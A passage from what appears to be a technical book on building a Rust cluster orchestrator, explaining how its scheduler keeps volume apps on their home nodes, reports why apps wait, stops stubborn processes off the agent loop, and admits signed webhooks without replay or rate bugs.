The pinned apps were only lucky: a label pin leaves the scheduler nowhere else to go. An unpinned app with a volume was worse off than the test. `placement_holds` decides whether a *running* placement can stay, and it said no for a stale or not-ready node, so a running database would have been restarted elsewhere on an empty volume. The upgrade cordon sets `ready: false` on the node being upgraded, so every `relish upgrade` walk would have done it on purpose.

So the rule is now stricter, and it matches what the manual already promised. Only two things released a volume's node at that point (neither does today, and the next sections say why): gossip no longer having it alive, and the operator's `placement.required` labels excluding it. Everything else is a reason to wait, and the waits say why:

```rust
enum HomeOutcome {
    Placed(Vec<crate::meat::types::Placement>),
    Wait { node: NodeId, reason: HomeWait },
}

enum HomeWait {
    Unreported,
    NotReady,
    NoRoom,
}
```

`Wait` is a struct-like variant: its fields have names, like a C struct inside a tagged union, and a `match` binds them by name (`HomeOutcome::Wait { node, reason } => ...`). `HomeWait` implements `std::fmt::Display`, the trait `{}` formatting calls, which is Rust's equivalent of Go's `String()` method, so the log line reads `waits for rb-2, which holds its volumes: it isn't ready` instead of printing a debug dump.

`placement_holds` gets the same rule for running apps. A fixed-replica app with a managed volume keeps its placement for as long as its node is alive:

```rust
if unheard.contains(&placement.node_id) || has_managed_volume(spec) {
    return true;
}
cache
    .get_node(&placement.node_id)
    .is_none_or(|node| node_can_run(node, spec, dns_required))
```

`Option::is_none_or` is true for `None`, and otherwise calls the closure on the value inside. It replaces a `let ... else` with an early return: a node the leader has no report for keeps its placements, and a reported one keeps them only if it can run the app.

We did think about keeping the old behaviour for "reported, fresh and not ready", which is real evidence of trouble, and moving only on silence. It doesn't help. A node that reports not ready still has the data, and a stateful app that's down until its node recovers is a better outcome than one that's up with nothing in it. Kubernetes makes the same call for local persistent volumes: the pod stays pending, bound to its node. An operator who really wants the app elsewhere moves it, or retires the node.

The first test builds the scheduler's view the way the leader does, from an `AggregatedState` with node `home` listed stale, through `build_cluster_cache` and `unheard_nodes`. Before the fix, it placed the app on `busy`. A second test does the same for a running app, and checks that a node gossip has declared dead still releases it.

The report worker's stalls are their own problem, and they're still open. Even with this fix, they make the leader move apps *without* volumes off a node that is running them fine.

## A restart is not a loss

"Gossip no longer has it alive" turned out to be the wrong line too. An outside tester ran three-node clusters on EC2, ran `systemctl restart bun` on the node holding a volume app, and watched the app turn up on another node within ten seconds, on an empty volume. The data was still on the first node, and `relish wtf` said everything was fine. They got the same result six times out of six.

The reason is a courtesy. On SIGTERM, Bun cancels its shutdown token, and the gossip loop's last act is `leave()`: it tells its peers it's leaving, so they don't spend five seconds suspecting it first. Peers mark it Left at once. The leader's next pass saw a node that was neither Alive nor Suspect, so `placement_holds` dropped the placement, `VolumeHome::reserve` skipped the home with `continue`, and the scheduler put the app wherever scored best. A reboot or a SIGKILL takes the slow route to the same place: Suspect for five seconds, then Dead.

Gossip can't tell "restarting" from "gone for good", and it shouldn't have to. A local volume is lost only when someone decides the node isn't coming back. So that decision now belongs to the operator. A managed-volume placement holds whatever gossip says, until the node is decommissioned:

```rust
fn keeps_volume_home(
    placement: &crate::meat::types::Placement,
    spec: &AppSpec,
    retired: &HashSet<NodeId>,
) -> bool {
    has_managed_volume(spec) && !retired.contains(&placement.node_id)
}
```

`retired` is built once per pass from the council's decommission records, with `.keys().map(NodeId::new).collect()`. `collect` builds whatever collection the left-hand side asks for, here a `HashSet<NodeId>`, so the same iterator chain could fill a `Vec` or a `BTreeSet` instead. A stopped app coming back gets the same treatment: `reserve` now answers `Wait { reason: HomeWait::Away }` for a home that is out of the cluster, and lets go only of one that was decommissioned.

Keeping the app back is only half of it. An app that silently doesn't run is barely better than one that silently runs empty, which is why the tester's `wtf` saying "all OK" mattered as much as the move. The council's per-app evidence (`/v1/diagnostics/apps`) now carries the home node when that node isn't a live member (the field was `volume_home_away` then; "Seven reasons to wait", below, replaces it). `relish status` and `relish inspect` print "waits for node-2, which holds its volume and is out of the cluster", the dashboard shows the app as blocked, and `wtf` raises a critical finding that names both ways out: bring the node back, or run `relish decommission-node` and accept an empty volume.

The cost is availability. A three-replica volume app that loses a node runs two replicas until the node returns or is decommissioned, where it used to get a fresh, empty third straight away. We think that's the right trade for local storage, and it's the one Kubernetes makes for local persistent volumes. If you want the app to survive losing a node without anyone stepping in, its data has to live somewhere other than that node.

The gated test `restarting_bun_on_a_volume_apps_node_never_moves_the_app` restarts the home node's agent the way systemd does: it cancels that node's shutdown token, keeps it down for fifteen seconds (well past the suspicion timeout), and checks that no other node runs the app or provisions a volume for it in that time. Then it starts the node again on the same data directory and checks the app comes back there, with the marker it wrote before the restart. Before the fix it failed about two seconds after the stop, with the app running on the other zone-`b` node.

### Labels say where to start, not where the data is

After all that, one thing besides a decommission still released a volume's home: labels. If the node no longer carried what the app's `placement.required` asked for, the scheduler let go of it. We'd kept that on purpose. An operator who edits `required` is asking for other nodes, aren't they?

They are, but what do they expect to happen to the database? We tried it on a three-node cluster on 1 January 2027. We changed `required` on an app with a volume, then asked for a move. Too late: the app had already started on the matching node, on a new, empty volume, and the move was refused because the app was already there. The old data sat on the old node, orphaned.

The other direction was worse (#3457). Take the label out of the *node's* `[node] labels`, restart its Bun, and the scheduler sees exactly the same thing: a node and an app that don't match. Nobody had touched the app, and it left its data behind all the same.

Our first idea was to tell the two apart. Record the `required` list each app was placed with, release the home only when the app's list has changed since, and keep it when only the node has. It needs a new field in council state, written by every decision, move, failover and restore. It also has to be refreshed when `required` changes and the node still matches, or a label removed months later looks like the app's doing. That's a lot of bookkeeping to preserve a behaviour that loses data when it works as designed.

So we dropped the behaviour instead. A label says where a replica may *start*. It says nothing about where its data is, and the scheduler never gives a home up over one, whoever changed it. In `Liveness::keeps` that's a matter of order, because the volume rule now comes before the labels are even read:

```rust
if keeps_volume_home(placement, spec, self.retired) {
    return true;
}
```

In `VolumeHome::reserve`, for an app with no placement left, it's one arm of a `match`:

```rust
match node.labels.compare(&required) {
    LabelMatch::Matches => {}
    LabelMatch::Differs => return wait(HomeWait::LabelsDiffer),
    LabelMatch::Unknown => return wait(HomeWait::LabelsUnheard),
}
```

`Differs` used to be `continue`, which skips to the next home. `wait` isn't a keyword: it's a closure a few lines up that wraps a reason in `HomeOutcome::Wait` with the node's name. And `HomeWait` gaining a variant meant its `Display` didn't compile until we'd written the words for it, which is the compiler doing our proofreading. (Both have changed shape since: see "Seven reasons to wait", below.)

One home that doesn't match holds back the whole app, even if the other replicas' homes do. Can't we start the ones that match? We'd like to, but the state machine records the nodes of each non-empty decision as *the* homes. Placing replica 0 alone would forget where replica 1's data is, and the next pass would start replica 1 somewhere empty.

What do we give up? Editing `required` no longer relocates a volume app by itself. `relish move` does that, with the data. And an app that quietly ignores its own config would be a bug report, so `relish wtf` says it. A running app gets a warning, `placement-label-mismatch`, and a waiting one is down, so `volume-home-mislabelled` is critical. Both name the node, the missing label and the way out, and the ways out differ: `relish move` needs a placed replica, so a waiting app has to match its home and start before it can move.

`wtf` works this out without a new field on the wire. The leader already lists each app's `volume_homes`, `/v1/cluster/nodes` has every node's labels, and the app's spec can be read back with its secrets left out. `read_mislabelled_homes` joins the three, reading eight specs at a time:

```rust
let specs: Vec<_> = futures_util::stream::iter(volume_apps)
    .map(|app| async move {
        let spec = read_spec(client, &app.app, &app.namespace).await;
        (app, spec)
    })
    .buffered(SPEC_READS_AT_ONCE)
    .collect()
    .await;
```

`map` turns each app into a future, and a Rust future does nothing until something polls it. `buffered(8)` is what polls: at most eight at a time, handing the results back in the original order. In Go you'd write a worker pool and a slice indexed by job. A spec that can't be read makes the check unknown, because "couldn't look" isn't "nothing wrong".

Two tests promised the old rule, and both now promise the new one. `a_volume_app_keeps_a_home_that_restarted_without_its_label` uses a real gossip node that restarts and says it has no labels. `a_failover_moves_a_volume_app_and_labels_dont_move_it_on` checks the other side: a failover still changes the home, even onto a standby that has since lost the label. `changed_required_labels_must_move_a_placement`, for an app without a volume, didn't change. That app has nothing to leave behind, so it still moves.

The new rule also changed who meets a drain. A volume app on a node without its label used to be gone before a drain could see it. Now it's there, and the drain treats it like any other volume app: it blocks by name, or moves cold with `--move-volumes`, to a node that has the label. Checking that turned up two gaps in what `relish drain` says. Its last line offered `--force` and `uncordon` for a blocked volume app and never `--move-volumes`, the one way on that takes the app along with its data. And when no node had the label, the status said "the leader is finding a node to move it to" for as long as you cared to watch. It now adds "which has to have disk=ssd".

### Seven reasons to wait

By now `HomeWait` had seven variants, and every one of them had a good sentence. Guess where the sentences went? Into the leader's log, every two seconds, on a node you'd have to find first. The API knew two of the seven. Cordon the node that holds your database, restart the app, and `relish apps` said `0/1` and left you to it (#3485).

The reason the API knew only two is that it never asked the scheduler. It worked them out again from the council's state and the member table, and the other five need what only the scheduling pass has: the nodes' reports and the room that's left. We could have recomputed those too, in the handler. Then we'd have two copies of the scheduler's judgement, and they'd drift apart.

So the pass keeps what it finds. `HomeWait` became a type that can go over the wire:

```rust
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum HomeProblemCode {
    Away,
    LabelsUnheard,
    LabelsDiffer,
    Unreported,
    NotReady,
    Cordoned,
    NoRoom,
    #[serde(untagged)]
    Other(String),
}
```

The first seven are written as plain strings, `"away"` to `"no_room"`. `#[serde(untagged)]` on the last variant tells serde to try it when none of the names fits, and to read the value as what's inside, here any string. So when a later release adds `"disk_failing"`, today's `relish` reads `Other("disk_failing")` instead of refusing the whole answer. And since the answer also carries the sentence, it can still tell you what's wrong.

Around it sits the status:

```rust
#[serde(tag = "status", rename_all = "snake_case")]
pub enum VolumeHomeProblem {
    None,
    Problem(HomeProblem),
    #[serde(other)]
    Unknown,
}
```

`tag = "status"` puts the variant's name in a field of that name, next to the variant's own fields, so a program can branch on `.status` without knowing how Rust lays out an enum. `#[serde(other)]` is the stricter cousin of `untagged`: a unit variant that catches every name serde doesn't know, and forgets what it was.

Why isn't it an `Option<HomeProblem>`? Because `None` would mean two things: "I looked, and it's fine" and "I haven't looked". A leader elected a second ago hasn't looked. If it answers "fine", a script waiting for the database to be fine believes it. For the same reason the field has no `#[serde(default)]`: an answer without it is an error, not good news.

Where does the leader keep it? We write desired state to Raft, but this isn't desired state. It's what one leader saw at one moment, and the next leader sees it again within seconds. An app can wait for days, and it shouldn't cost a log entry. So it lives in memory, in a `tokio::sync::watch` channel on the council node:

```rust
self.last_look_at_homes
    .send_replace(Some(std::sync::Arc::new(look)));
```

A `watch` channel holds just one value, the latest. Unlike `send`, `send_replace` works when nobody is listening. The API handler takes a copy with `.borrow().clone()`, and as the value is an `Arc` (a pointer with a shared reference count), that copies the pointer, not the map.

Memory has a catch: it can be stale without looking it. So the look carries the Raft term it was made in and the time, and the handler checks both. Another term's look doesn't count, and neither does one older than 30 seconds. Why 30? The pass runs every two seconds, even when nothing changes, so a healthy leader would have to miss fifteen in a row. A busy pass that waits for a few slow council writes stays under it.

One thing is easy to miss when you move a check from the handler to the pass. The pass skips an app that has all its placements, as there's nothing to decide. But a volume app on a node that died has all its placements, and it's down. So the pass now looks at placed homes too, just for `Away`, before it skips.

`reserve` also used to stop at the first home that had to wait. Now it judges them all, because an app with two problems shouldn't hide one of them: you fix the first, and the app still doesn't start. The answer names the home with the lowest replica number and counts the rest. We thought about listing them all, and decided the count was enough until someone asks.

How long has the app waited? That's the next question, and the answer decides whether a node that "isn't ready" is a node that's booting or one that's broken. So `LastLook` keeps an `Instant` with each problem, the time this leader first saw it, and each new look takes it over from the look it replaces. What counts as the same problem is the same app, replica, node and code: if any of them changes, the clock starts again. It also starts again with a new leader, which has no way to know what the last one saw. So `for_secs` means "at least this long", and that's what `relish` prints: `(for at least 1m 15s)`.

Then there are the readers. `relish apps`, `relish inspect`, `relish apply --wait`, `relish agent explain` and the dashboard each had their own wording for the two reasons they knew, and five wordings for seven reasons is thirty-five sentences to keep in step. They now all call one method, `HomeProblem::describe`. And what do they do with `Unknown`? If the app runs all its replicas, nothing: nobody needs to read about a doubt that doesn't matter. If it doesn't, they say that the leader can't say yet.

Two places turned "I don't know" into "it's fine" all by themselves. `relish apps db` read the leader's answer with `unwrap_or_default()`, which swaps an error for an empty list, so with no leader you got a list with no reasons and no hint that any were missing. It prints a warning now. And `relish apply --wait` called an autoscaled app ready once everything *placed* was running, which a replica waiting for its node isn't. `unwrap_or_default` is a handy method, and worth a second look each time you type it: would the default be true?

`relish wtf` got a finding for each reason, because each has a different way out. Before, a cordoned home came out as `under-replicated`, and the next step was to read the app's logs. An app that doesn't run has none.

Should all of them be critical? Our first version said yes, more or less, and the first review said no: an OS rollout cordons a node, reboots it and lets it go, and a red line for each node it passes teaches you to ignore red lines. So the rule is one question: does this wait normally end by itself? A cordon that a rollout, an upgrade or a fault holds does, so it's a warning. If you hold it too, nobody lifts it but you, and it's critical. A node that isn't ready yet is a warning for a minute, which is where `for_secs` earns its place, and critical after that.

One case needed care: a forced drain stopped the app, and then its node went away. "Bring the node back" is true and doesn't help, because the drain still holds the app stopped. So the suggestion starts with `relish uncordon`. If the app has a standby copy the failover is still there, but second: it's the faster way out, and it gives up whatever was written after the last copy. We don't put the choice that loses data first when there's one that doesn't. Four other findings can name that node, and each had its own sentence with the failover in front, so `every_finding_about_a_dead_node_uncordons_before_it_fails_over` builds the whole report and checks the order in all of them.

The rest of the row has enums too: why a quota blocks the app, why a replica has no node, where the standby copy stands. Some of them are also stored in the council's state, and stored state has to *refuse* what it doesn't know, because a node that skips an entry it can't read has different state from the others. An answer has to do the opposite. So the same type needs both behaviours, and a small wrapper gives it the second one:

```rust
#[serde(untagged)]
pub enum Reported<T> {
    Known(T),
    Unknown(serde_json::Value),
}
```

The `T` is a *type parameter*, like a template argument in C++ or a type parameter in Go: `Reported<UnplacedReason>` is the enum with `UnplacedReason` in the first arm. `untagged` tells serde to write no arm name, and to try the arms in order when it reads. A reason we know lands in `Known`. Anything else is still valid JSON, so it lands in `Unknown` and the other forty apps' rows read as usual. `Display` then says "a value this release can't read (no_gpu_driver)", which you can at least search for.

Notice what it doesn't say: that the other side is newer. `untagged` tries `T`, and when that fails it throws the error away and tries the next arm, so a value of ours with a typo in it lands in `Unknown` too. `why_unreadable` decodes the JSON as a `T` once more, only to get the error back.

The wrapper has a trap as well. It turns an answer that fails into an answer with a hole in it, and somebody has to look at the hole. Write `.known().unwrap_or_default()` on a list of volumes and a list nobody could read becomes an empty one: "nothing there, go ahead and delete". So `Reported` belongs only around values whose reader checks for `Unknown`.

`a_waiting_app_says_which_of_the_seven_reasons_applies` goes through a table of seven ways to break a node and checks the code for each, and `a_replica_waiting_beside_a_running_one_says_which_reason_applies` does the same with a healthy replica next to it. `a_pass_that_only_finds_a_wait_is_answered_and_commits_nothing` runs the loop `bun` runs on a real council, waits for two more passes and compares the last Raft log index. It hasn't moved.

One older test had quietly stopped testing. `an_early_pass_leaves_a_volume_app_on_a_node_whose_labels_are_not_known_yet` catches a leader that reads "not heard yet" as "none", and it did so by watching a volume app leave its home. That app no longer leaves for any label, so the test passed with the bug put back. An app without a volume now runs beside it, and with the bug that one moves. When a rule gets stricter, look for the tests that leaned on the old one to fail.

The manual's recipe for getting back a volume left on another node leaned on the old rule too: stop the app, then steer it with a label. A stopped app remembers its home, so now it would wait. `relish delete` forgets the home and keeps the volumes, so the recipe deletes the app, after it has put the label on the node. The order matters most under GitOps, where the next sync creates a deleted app again within seconds: the label has to be in the repository before the delete, or the app may start on a third node.

## Changing a running app

An audit of the scheduler after 0.1.3 found three holes, all in what a pass believes about placements it committed earlier.

The first was a lag. A pass starts from the nodes' reports, and a report trails the council by a tick or more. Commit app `a` (600m) to a 1000m node, and the next pass, working from a report that doesn't list `a` yet, sees 1000m free and happily commits app `b` (another 600m) to the same node. Now each pass rebuilds what the reports are missing before it admits anything: for every committed placement beyond the replicas its node reports, it reserves the committed footprint in the pass's cache (#432).

The second was a daemon set paying for itself twice. A daemon's eligibility asked "does this node have room for a copy?", and on a node already running the 600m copy the answer was no (400m left), so the next decision dropped the healthy copy it was asking about. The pass now credits each node's committed copy back before asking (#433), but only in a throwaway view of the cache. The real cache keeps the allocation, so no other app can spend that room.

The third was a spec change slipping past admission. Raise an app's request from 600m to 2000m, or change its `placement.required` to another zone, and the old placement still counted as converged: `placement_holds` asked whether the node was alive and ready, never whether it still admitted the spec. The first fix proposed dropping the app's placements in the state machine whenever its request or selector changed. That would have been correct, and it would have retired every replica at once: each node agent rolls its own replicas to a new spec, and a node with no placement for the app stops it. A memory bump would have been an outage.

So the pass revalidates each placement where it runs instead, in `Liveness::keeps`:

```rust
if keeps_volume_home(placement, spec, self.retired) {
    return true;
}
if cache
    .get_node(&placement.node_id)
    .is_some_and(|node| node.labels.compare(&required) == LabelMatch::Differs)
{
    return false;
}
placement_holds(placement, spec, cache, self.alive, self.suspect,
    self.unheard, self.dns_required) && admits_in_place(placement, spec, cache)
```

The order is the policy. A managed-volume app stays on its home whatever else is going on, a new request or a new selector included, since its data is there. For any other app, a changed hard selector is the one spec change that moves a replica, because the operator asked for other nodes. (Until #3457 the selector came first, and moved volume apps too.) What's left must also fit: `admits_in_place` credits back the footprint the placement was committed with and checks the new request against what's left, because the resized replica replaces the old one rather than running beside it. A replica that passes keeps its node, and the decision records its new footprint, so a resize rolls in place. One that doesn't fit is placed elsewhere.

The daemon credit had to learn the same lesson. Crediting the copy at the *new* request would let a daemon grown from 600m to 900m claim 900m of room it never had, so the scheduler gets the footprints the copies were committed with (`with_daemon_credit`) and trades each one for the new request. A copy that runs without a committed placement (one on its way out) earns no credit at all.

There is a window this leaves open: a node agent can roll to the new spec before the leader's next pass decides the replica must move. The pass then places it elsewhere and the agent retires it, a tick later. We took one tick of a replica running where it shouldn't over a guaranteed outage for every resize.

The tests in `revalidation_in_place` pin each rule down, including where the fixes meet: a replica no node has reported yet is resized against its rebuilt footprint, not on top of it, and a volume app whose request outgrows its home stays there even while that home is restarting.

## Two seconds is too eager

Each node's placement reconciler polls the leader every couple of seconds and deploys whatever its share of the placements says. If a deploy failed, the next poll simply tried again. Kubernetes has `CrashLoopBackOff` for exactly this; we had a supervisor back-off for instances that crash after starting, but a deploy that never produces a running instance never reaches the supervisor. The V02 soak found the result: an app whose binary had been truncated by a power cut reached generation `g170` in eight minutes, every attempt a fresh container, a fresh journal entry and a fresh log line.

`DeployBackoff` remembers consecutive failures per placement and the specification they were for. The same specification waits 5 s, then 10, 20, 40, up to five minutes; a changed specification is new desired state and is tried at once, with the count reset. Success clears the record, and so does the leader withdrawing the placement. Eight minutes of a broken app is now a handful of attempts, and the journal says when the next one is due.

## A stubborn process shouldn't freeze the node either

We moved deploys off the command loop and thought we were done. The V02 soak disagreed. Its journals filled with `agent status timed out`, `snapshot collection failed or timed out` every five seconds, and `retirement of … exceeded ten seconds; ownership retained`, all on a node that was doing nothing more exciting than retiring a few apps.

The apps were `busybox sleep` and `httpd`. Run as PID 1, both ignore SIGTERM, and so do plenty of shell scripts. That's fine as far as correctness goes: the stop sends SIGTERM, waits out the ten-second grace, sends SIGKILL and confirms the exit. The trouble was *where* it waited. `Stop` and `Retire` still ran inside `handle_command`, so the loop sat in that grace for ten seconds per app. Status requests timed out behind it (their limit is five seconds). The report worker gave up. A second retirement queued behind the first, and a third behind that. A burst of stubborn retirements made the node deaf for tens of seconds.

The fix follows the deploy worker's rule: slow waiting moves to a task, and every state change stays on the loop. A stop now has three parts:

1. `begin_app_stop` runs on the loop. It retires the schedule, withdraws the app's routing and moves its instances to `Stopping`. Nothing's been signalled yet.
2. `app_exit_wait` builds a future that owns clones of everything it needs (the grill, the drain tracker, the grace) and borrows nothing from the agent. It drains each replica, sends SIGTERM, waits out the grace and escalates to SIGKILL, for every replica at once.
3. `finish_app_stop` runs on the loop again, once the wait reports back. It records `Stopped`, commits job phases and releases the instances' artifacts and discovery keys. A retirement then forgets ownership, and a lease retirement removes its test storage.

The signature of the middle step is where Rust earns its keep:

```rust
fn app_exit_wait(
    &self,
    stop: &AppStop,
) -> impl std::future::Future<Output = Result<(), BunError>> + Send + 'static {
    // … clone the grill, the drains, the grace …
    async move {
        let waits = ids.iter().map(|id| {
            drain_and_stop_instance(&drains, &grill, id, grace, confirmation_timeout)
        });
        futures_util::future::join_all(waits)
            .await
            .into_iter()
            .find_map(Result::err)
            .map_or(Ok(()), Err)
    }
}
```

`'static` is the promise that the future holds no borrowed references, so it can outlive the call that made it. If the `async move` block had quietly captured `self`, the compiler would reject the signature, because `self` is only borrowed for the length of the call. In Go you'd find that mistake at run time, as a data race; here it doesn't build. `join_all` polls every replica's wait together, so three stubborn replicas cost one grace, not three.

The agent keeps these futures in a `tokio::task::JoinSet`, a set of spawned tasks you can await in completion order, and the loop's `select!` gains one arm:

```rust
Some(outcome) = self.stop_waits.join_next_with_id(),
    if !self.stop_waits.is_empty() => {
    self.complete_app_stop(outcome).await;
}
```

The `if` after the future is a `select!` precondition: while nothing is stopping, the branch is switched off rather than polled. `join_next_with_id` hands back the finished task's id even when the task panicked, which is how the loop always finds the callers waiting on that stop, so nobody waits forever.

Moving the wait off the loop opened gaps that the old serial code closed by accident, because nothing else could run in the middle of a stop. Each one needed an explicit answer:

- **A second stop of the same app** joins the pending one. It doesn't signal again, and both callers get the outcome.
- **A deploy of an app that's still stopping** is refused with "still stopping; retry". The reconciler retries anyway, and a deploy mustn't replace instances that a stop still owns. The refusal covers the whole apply: a standalone `relish apply` of several apps fails if any one of them is still stopping, and goes through once that stop confirms.
- **Shutdown with stops pending** aborts the waits (shutdown SIGTERMs and kills everything itself) and tells each caller the stop was unconfirmed, so they keep what they own.
- **A crash mid-stop** leaves the instances owned and unconfirmed, exactly as before. In a cluster the reconciler still has them recorded, so it sends `Retire` again after the restart, and that stop starts over. A standalone `relish stop` has no reconciler behind it: if the agent crashes mid-stop, the request is lost, and you run `relish stop` again.
- **The egress fence**, which stops an app whose kernel egress policy has vanished, used to call the inline stop from the health tick, so it stalled the loop in exactly the same way. It now starts the same off-loop stop. If a stop is already pending for that app, the fence marks it instead, and if that stop then fails, its completion force-kills the app straight away rather than waiting for the next tick.

The agent was only half the stall. On each cycle the node's placement reconciler sent `Retire` for every app it no longer owned, one at a time, and gave each ten seconds for queueing and reply. That's the same ten seconds as the stop grace, so a stubborn app's retirement *always* timed out on the first try, and five of them held up the reconciler (and every deploy queued behind it) for fifty seconds. The deadline now comes from the stop itself: `stop_completion_bound` adds up the worst case (a drain of up to one grace, the grace, and three runtime confirmation timeouts), and the reconciler adds its queueing allowance on top. A cycle's retirements go through `buffer_unordered(4)`, a stream adaptor that keeps up to four futures in flight and yields each result as it lands, so five stubborn retirements cost about one grace, not five. A test with a stand-in agent whose every stop takes a grace checks that each of three retirements succeeds on its first attempt and that all three stops are in flight at once: the last one starts before the first one ends. It first checked the wall time instead, three retirements inside two graces, but wall time also counts the checkpoint write after each stop. With the host's disk busy those writes pushed a run to 3.66 s although the stops had overlapped (#2305). Overlap is what the fix promises, so it's what the test measures. Put `buffer_unordered(1)` back and it still fails, because the second stop then starts only after the first has ended.

What didn't change is the guarantee that matters: a port, an address or a volume is released only after the runtime has confirmed the old process is gone. `Retire` still answers only after the exit, and the tests hold both ends of that. With a process-runtime workload running `sh -c "trap '' TERM; sleep 60"`, `Status` must answer in under a second while the stop waits, the stop must take at least the grace and end with the process gone, a retirement must keep its instance listed until the exit, and two stubborn stops must finish in under 1.8 graces (one after the other they can't take less than two). Each of those fails against the old loop. The overlap test, for example, reported `4.03s for two 2s graces`.

### Retire first, deploy second

Side-by-side retirements fixed the stops. They didn't fix the order. A reconcile cycle deployed first, one app at a time, and each deploy may wait up to five minutes for its terminal event. Only then did it retire the placements that had left the node. After a node went stale, or when a cluster powered back on, the surviving nodes had a wave of rescheduled replicas to start, and every retirement on those nodes queued behind the wave. The V02 soak saw it as test-lease cleanup: the owner was the leader, busy rolling out frontend replicas it had inherited from a killed worker, and the release outlived `lease_retirement_bound`, whose doc comment had to admit the gap ("a deploy it's still finishing runs first").

Two changes close it. The cycle now retires before it deploys. A retirement only covers placements that are already gone from this node, so running it first costs no availability, and it frees ports, addresses and volumes for the deploys that follow. That handles what was due when the cycle started. For what becomes due *during* a long deploy, the reconciler already polled the leader on every tick while it waited (the producer can need this node's withdrawal receipt before it can finish). It used to throw that answer away. Now it retires whatever the fresh answer says has left.

Retiring in the middle of a deploy raises the one-writer question from #267. What if the app that's deploying is the one the fresh answer withdraws? The retirement skips it: `retire_departed` takes the in-flight placement as `busy`, and it waits for the next cycle, after its deploy has finished. The agent would refuse the overlap anyway (a stop of an app that's deploying gets `WorkloadBusy`, a deploy of an app that's stopping gets "still stopping"), but the reconciler shouldn't lean on refusals it then has to retry. The other direction matters too. If a fresh answer withdraws an app the cycle hasn't reached yet, the cycle skips it rather than deploying it from the older answer. For a volume app that the leader has just moved elsewhere (#269), that stale deploy would have been a second writer on another node.

The retirement code moved into a small struct that borrows what it needs from the reconciler:

```rust
struct Retirer<'a> {
    node_name: &'a str,
    cmd_tx: &'a mpsc::Sender<AgentCommand>,
    client: &'a reqwest::Client,
    // ...
}

impl Retirer<'_> {
    async fn retire_departed(
        &self,
        applied: &mut AppliedMap,
        leader_url: &str,
        assignments: &NodeAssignments,
        busy: Option<&(String, String)>,
    ) -> Option<()> { /* ... */ }
}
```

`<'a>` is a lifetime parameter. A struct that holds references has to say how long they're valid, and `'a` names "as long as the reconciler's own values", so the compiler rejects any `Retirer` that could outlive them. In C you'd just store the pointers and hope. In the `impl` we don't care which lifetime it is, so `'_` asks the compiler to fill it in. The map of owned placements is *not* in the struct. It's passed as `&mut AppliedMap` on each call, because the deploy loop changes it between calls, and Rust won't let one value hold a long-lived mutable borrow while another piece of code writes to the same map.

There was one trap. While the reconciler retires, it isn't reading the deploy's event stream. The agent never lets a slow reader hold a deploy hostage: when the stream's buffer is full, it closes the stream, and the reconciler would then see a perfectly healthy deploy as "closed without an outcome". So the stream now drains on its own task. `tokio::spawn` returns a `JoinHandle`, which is itself a future that resolves to the task's result, so `select!` can wait on it exactly as it waited on the inline future before. On shutdown the reconciler calls `abort()` on it instead of leaving it to run out its five minutes.

Four tests pin this down, each with a stand-in leader whose answer the test rewrites mid-flight. A retirement due at the start of a cycle must reach the agent before the cycle's deploy, which never finishes. A lease released while a deploy hangs must be retired and acknowledged well inside `lease_retirement_bound`. A volume app that leaves the node during its own deploy must be retired only after that deploy completes, and redeployed only after the retirement answers. A placement withdrawn during another app's deploy must never be deployed. Three of them failed against the old order; the fourth passes either way and fails as soon as the `busy` exclusion is removed.

## What we deferred

Blue-green deploys, autoscaling, the Lettuce GitOps engine, and Kubernetes migration tools are all Phase 9. The `DeployPhase` enum already carries the blue-green states (you'll have spotted `StartingGreen` and friends in the transition tests), and the agent dispatches `strategy = "blue-green"` to its own path, but we'll cover that in Chapter 9. Rolling deploys with automatic rollback cover the vast majority of production deployment needs, and they're the foundation everything else builds on.

### Queueing a webhook is an observable operation

A valid signature doesn't prove the sync loop received a notification. The HTTP
handler used to discard a failed channel send and return 202 even after the
receiver had gone away. On a standalone API it reserves queue capacity first
and returns 503 if the loop is unavailable or its queue is full. Only an authenticated, validated
delivery uses the reservation and receives “sync queued”.

The reservation also prevents an awkward retry bug. Validation records the
delivery ID for replay protection; doing that before discovering a full queue
would make the provider's retry look like a replay. We reserve before validation,
so a rejected delivery can be retried after capacity becomes available. Tests
close the receiver and fill the queue, then drain one slot and retry the same ID.

In a cluster, a local notification is too weak: a follower can consume it while it is idle, and a leader can lose it during handover. An authenticated request arriving at a follower is forwarded with its original raw body, signature or GitLab token and delivery ID. The leader returns 202 only after Raft commits a pending trigger generation and a bounded delivery receipt. An unavailable leader, rejected write or forwarding loop returns 503; a canceled or failed admission restores the local replay and rate reservation so the provider can retry.

The runner watches committed trigger generations and leadership changes as well as the polling timer. A new leader sees accepted pending work immediately. A successful run acknowledges the generation it captured before starting; a newer webhook arriving during that run stays pending for another run. Failure keeps the trigger pending and uses the existing retry backoff. Stale status updates preserve newer generations and the bounded replay receipt inventory instead of overwriting them. That inventory retains the most recent 1,000 committed receipts (the digest of a signed body, or of a GitLab delivery id); an older delivery can be admitted again after eviction.

The handover tests cover the persisted trigger and replay receipt before a run starts. Resource and status writes continue to use the runner’s existing Raft writes and periodic drift reconciliation. An entire Git sync has no captured leadership-term guard or atomic transaction.

The five-second admission budget surrounds the whole handler, including waiting for the validator mutex and reading follower metadata. Timing just the eventual HTTP exchange leaves an unbounded queue before that timer starts. If the whole budget expires, dropping the inner future drops its admission guard and restores the local reservations. The tests hold each real lock across an HTTP request, require a 503 with no trigger or wakeup, then release it and retry the exact delivery ID with a one-request rate budget.

The same idea had one more place to go. Inside the validator, the replay check
recorded the delivery ID and only then asked the rate limiter (B10). A delivery
over the per-minute budget was refused as rate-limited, but its ID was already
in the "seen" set, so when GitHub retried it a minute later it was refused
again, this time as a replay, and stayed refused until the ID aged out of the
set. Admission is now all or nothing: both checks run first, and only a
delivery that passes both records its ID and takes a slot in the window.

Testing that needed control of time. The window used to read
`Instant::now()` directly, so a test would have had to sleep for a minute. The
validator now holds a clock:

```rust
pub type Clock = Box<dyn Fn() -> Instant + Send>;
```

`dyn Fn() -> Instant` is a *trait object*: any closure or function that takes
nothing and returns an `Instant`, called through a pointer, much like a
function pointer in C that can also carry captured state. `Box` puts it on the
heap because different closures have different sizes, and `+ Send` lets the
validator move between threads inside its `Mutex`. Production passes
`Box::new(Instant::now)`; the test passes a closure that adds a shared counter
of seconds to a fixed start. It exhausts a budget of one, gets a second
delivery refused as rate-limited, moves the clock 61 seconds on, and expects
that same delivery to be accepted, and a replay of it after that to still be
refused. Before the fix the retry failed as "duplicate delivery ID (replay)".

## Compiling a tree without losing namespace ownership

